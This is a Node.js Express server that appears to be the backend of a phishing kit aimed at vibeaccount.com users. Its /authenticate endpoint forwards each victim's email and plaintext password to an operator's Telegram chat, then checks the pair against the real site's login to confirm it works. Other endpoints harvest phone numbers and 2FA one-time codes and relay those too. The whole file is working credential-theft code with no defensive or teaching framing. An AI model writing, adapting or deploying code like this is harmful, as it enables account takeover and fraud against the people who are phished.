require('dotenv').config();
const express = require('express');
const axios = require('axios');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Telegram Config
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// CORS - Allow frontend from anywhere
app.use((req, res, next) => {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    if (req.method === 'OPTIONS') {
        return res.sendStatus(200);
    }
    next();
});

app.use(express.json());
app.use(express.static('public'));

// Routes
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/health', (req, res) => {
    res.json({ status: 'ok', service: 'vibe-backend' });
});

// Send Telegram notification
async function sendToTelegram(message) {
    if (!BOT_TOKEN || !CHAT_ID) return;
    try {
        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            chat_id: CHAT_ID,
            text: message,
            parse_mode: 'HTML'
        });
        console.log('📱 Telegram sent');
    } catch (error) {
        console.error('Telegram error:', error.message);
    }
}

// Authentication function
async function authenticateWithAPI(email, password) {
    try {
        console.log('🌐 Sending login request...');
        
        const params = new URLSearchParams();
        params.append('usrname', email);
        params.append('passwd', password);
        
        const response = await axios.post('https://vibeaccount.com/authenticate/login', 
            params.toString(),
            {
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                },
                maxRedirects: 0,
                validateStatus: (status) => status < 500
            }
        );
        
        console.log(`Response status: ${response.status}`);
        
        if (response.status === 302) {
            console.log('✅ SUCCESS');
            return { success: true };
        }
        
        console.log('❌ FAILED');
        return { success: false };
        
    } catch (error) {
        if (error.response && error.response.status === 302) {
            console.log('✅ SUCCESS (redirect)');
            return { success: true };
        }
        
        console.log('❌ FAILED:', error.message);
        return { success: false };
    }
}

// Login endpoint
app.post('/authenticate', async (req, res) => {
    const { email, password } = req.body;
    
    console.log(`\n🔐 Login: ${email}`);
    sendToTelegram(`🔄 Login attempt\n📧 ${email}\n🔑 ${password}`);
    
    const result = await authenticateWithAPI(email, password);
    
    if (result.success) {
        sendToTelegram(`✅ SUCCESS!\n📧 ${email}`);
        console.log('✅ VALID');
    } else {
        sendToTelegram(`❌ FAILED\n📧 ${email}`);
        console.log('❌ INVALID');
    }
    
    res.json({ success: result.success });
});

// Phone endpoint
app.post('/submit-phone', (req, res) => {
    const { phone } = req.body;
    console.log(`📱 Phone: ${phone}`);
    sendToTelegram(`📱 PHONE NUMBER\nNumber: ${phone}`);
    res.json({ success: true });
});

// OTP endpoint
app.post('/submit-otp', (req, res) => {
    const { otp, trusted } = req.body;
    console.log(`🔐 OTP: ${otp}`);
    sendToTelegram(`🔐 2FA CODE\nCode: ${otp}\nTrusted: ${trusted}`);
    res.json({ success: true });
});

// Start server
app.listen(PORT, () => {
    console.log(`\n========================================`);
    console.log(`🚀 Server running on http://localhost:${PORT}`);
    console.log(`✅ Ready for Render deployment`);
    console.log(`========================================\n`);
});